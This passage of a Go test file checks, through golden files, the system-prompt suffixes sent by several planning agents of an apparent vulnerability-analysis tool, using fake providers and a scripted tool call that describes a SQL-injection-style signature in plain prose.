			_, _, err := RunFeatureTestReviewer(testContext(t), PlanningDeps{Registry: newFakeRegistry(t, provider)}, baseFeatureTestReviewerInput(t))
			require.NoError(t, err)
			return provider
		}},
		{"test_picker_system_suffix.golden", testPickerSystemPrompt, func(t *testing.T) *agenttest.FakeProvider {
			provider := &agenttest.FakeProvider{Turns: []agenttest.FakeTurn{pickTurn(testPickerCandidates()[1])}}
			_, _, err := RunTestPicker(testContext(t), PlanningDeps{Registry: newFakeRegistry(t, provider)}, testPickerInput())
			require.NoError(t, err)
			return provider
		}},
		{"signature_extractor_system_suffix.golden", signatureExtractorSystemPrompt, func(t *testing.T) *agenttest.FakeProvider {
			provider := &agenttest.FakeProvider{Turns: []agenttest.FakeTurn{
				agenttest.TurnToolUse("s1", signatureExtractorSubmitTool, map[string]any{
					"extractable":   true,
					"artifact_kind": "application_code",
					"vuln_signature": []map[string]string{
						{"axis": AxisSinkAPIFamily, "value": "raw-sql-string"},
						{"axis": AxisSourceKind, "value": "query"},
						{"axis": AxisFrameworkLayer, "value": "repository"},
					},
					"feature_signature": map[string]any{
						"description":        "Lists a signed-in user's records in a chosen state.",
						"intended_inputs":    []string{"A state name from the fixed set"},
						"rejected_inputs":    []string{"A state value that carries query syntax"},
						"preconditions":      []string{"The caller is signed in"},
						"success_response":   "The caller's records in that state.",
						"rejection_response": "A client error with no records.",
						"regression_signals": []string{"A known state still returns records"},
					},
				}),
			}}
			_, _, err := RunSignatureExtractor(testContext(t), PlanningDeps{Registry: newFakeRegistry(t, provider)},
				SignatureExtractorInput{CodeContext: CodeContext{Summary: "an order search formats the status filter into SQL"}, Model: DefaultModel})
			require.NoError(t, err)
			return provider
		}},
	}
	for _, tt := range tests {
		t.Run(tt.golden, func(t *testing.T) {
			sent := systemText(tt.run(t).Captured[0].System)
			suffix, found := strings.CutPrefix(sent, tt.prompt)
			require.True(t, found, "the system prompt sent to the provider does not start with the agent's prompt")
			agenttest.AssertPromptGolden(t, *updateGolden, tt.golden, suffix)
		})
	}
}
